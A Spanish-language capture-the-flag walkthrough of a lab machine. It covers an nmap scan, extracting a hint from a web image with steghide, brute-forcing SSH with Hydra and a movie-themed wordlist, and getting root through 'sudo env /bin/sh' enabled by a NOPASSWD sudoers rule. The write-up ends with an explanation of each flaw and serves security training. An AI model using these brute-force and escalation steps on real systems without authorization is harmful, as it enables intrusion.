
**IP objetivo:** `172.17.0.2`

## 1. Reconocimiento (Nmap)

Realizamos un escaneo de puertos para identificar servicios abiertos:

**Comando:**
```bash
sudo nmap -T5 -sS -p- 172.17.0.2
```

**Salida:**
```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Tenemos 2 puertos abiertos: **22/tcp** (SSH) y **80/tcp** (HTTP). Revisemos la página web.

## 2. Análisis de la página web

![Pasted image 20261218112839](Pasted%20image%2020261218112839.png)

Vemos que solo hay una imagen. Revisé el código fuente y no encontré nada interesante, así que se me ocurrió descargar la imagen. Usé `exiftool` para revisar sus metadatos, pero tampoco había nada interesante. Entonces descubrí que existía una herramienta para esteganografía.

> [!info] ¿Qué es la esteganografía?
> La esteganografía es la técnica de ocultar información dentro de otro archivo (una imagen, audio, video, etc.) de forma que su existencia no sea evidente a simple vista. A diferencia de la criptografía, que oculta el *contenido* de un mensaje, la esteganografía oculta el *hecho* de que existe un mensaje. Herramientas como `steghide` permiten incrustar y extraer archivos dentro de imágenes JPEG, a menudo protegidos con una contraseña.

## 3. Esteganografía (steghide)

Revisando la imagen con `steghide` obtenemos lo siguiente:

**Comando:**
```bash
steghide info tron.jpeg
```

**Salida:**
```
"tron.jpeg":
  formato: jpeg
  capacidad: 1.5 KB
¿Intenta informarse sobre los datos adjuntos? (s/n) s
Anotar salvoconducto:
  archivo adjunto "disco.txt":
    tamaño: 139.0 Byte
    encriptado: rijndael-128, cbc
    compactado: si
```

Esto nos demuestra que hay algo oculto en la imagen; solo falta extraerlo. Como podemos ver, pide una contraseña o palabra clave, así que intentemos dejándola vacía:

**Comando:**
```bash
steghide extract -sf tron.jpeg
```

**Salida:**
```
Anotar salvoconducto:
anotó los datos extraídos en "disco.txt".
```

Tenemos el archivo, y al leerlo obtenemos lo siguiente:

> **Contenido de `disco.txt`:**
>
> quorra
>
> "Lo que pasa con la perfección es que es incognoscible. Es imposible, pero también está justo frente a nosotros todo el tiempo."

## 4. Fuerza bruta (Hydra)

Vemos esto y nos damos cuenta de que `quorra` podría ser un usuario, pero al usar Hydra con listas de palabras genéricas para la contraseña no tuvimos éxito. Entonces se me ocurrió armar una lista de palabras referente a la película (se le puede pedir a una IA para agilizar el trabajo de crearla).

Con la lista lista, probamos lo siguiente:

**Comando:**
```bash
hydra -L tron.txt -P tron.txt ssh://172.17.0.2
```

- `-L tron.txt`: archivo con la lista de posibles nombres de usuario.
- `-P tron.txt`: archivo con la lista de posibles contraseñas (la misma wordlist, ya que también probamos palabras de la lista como contraseña).
- `ssh://172.17.0.2`: protocolo y objetivo contra el que se ejecuta el ataque de fuerza bruta.

**Salida:**
```
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: <usuario>   password: <contraseña>
```

Obtenemos tanto el usuario como la contraseña:

<details><summary>Mostrar credenciales</summary>Usuario: `tron`<br>Contraseña: `tron`</details>

## 5. Acceso SSH

Nos conectamos con las credenciales obtenidas:

**Comando:**
```bash
sudo ssh tron@172.17.0.2
```

**Salida:**
```
tron@172.17.0.2's password:
```

## 6. Escalada de privilegios

Ya dentro de la shell, revisamos qué permisos tiene el usuario actual:

**Comando y salida:**
```bash
whoami
tron

sudo -l
Matching Defaults entries for tron on 2d9638ce9b2b:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User tron may run the following commands on 2d9638ce9b2b:
    (ALL) NOPASSWD: /usr/bin/env
```

Vemos que podemos ejecutar `env` sin contraseña, así que usamos el recurso GTFOBins y obtenemos el siguiente comando para escalar:

**Comando:**
```bash
sudo env /bin/sh
```

**Salida:**
```
whoami
root
```

Con esto confirmamos acceso como `root` y la máquina queda completada.

## 7. Explicación técnica de la vulnerabilidad

El vector inicial combina dos fallas de diseño: primero, la imagen de la página web ocultaba, mediante esteganografía (`steghide`), un archivo de texto con una pista (el nombre `quorra`) sin protegerlo con contraseña, lo que permitió extraerlo directamente. Esa pista llevó a construir una wordlist temática con la que, por fuerza bruta (Hydra), se obtuvo una credencial débil y reutilizada (usuario y contraseña iguales) para el servicio SSH.

Una vez dentro, la escalada de privilegios se debió a una mala configuración de `sudoers`: al usuario se le permitió ejecutar `/usr/bin/env` con `NOPASSWD`. Como `env` puede usarse para lanzar cualquier otro programa heredando los privilegios de la invocación (`sudo`), esto permite obtener una shell como `root` sin restricciones, tal como documenta GTFOBins para este binario.

**Recursos:**
- https://gtfobins.org/gtfobins/env/#shell
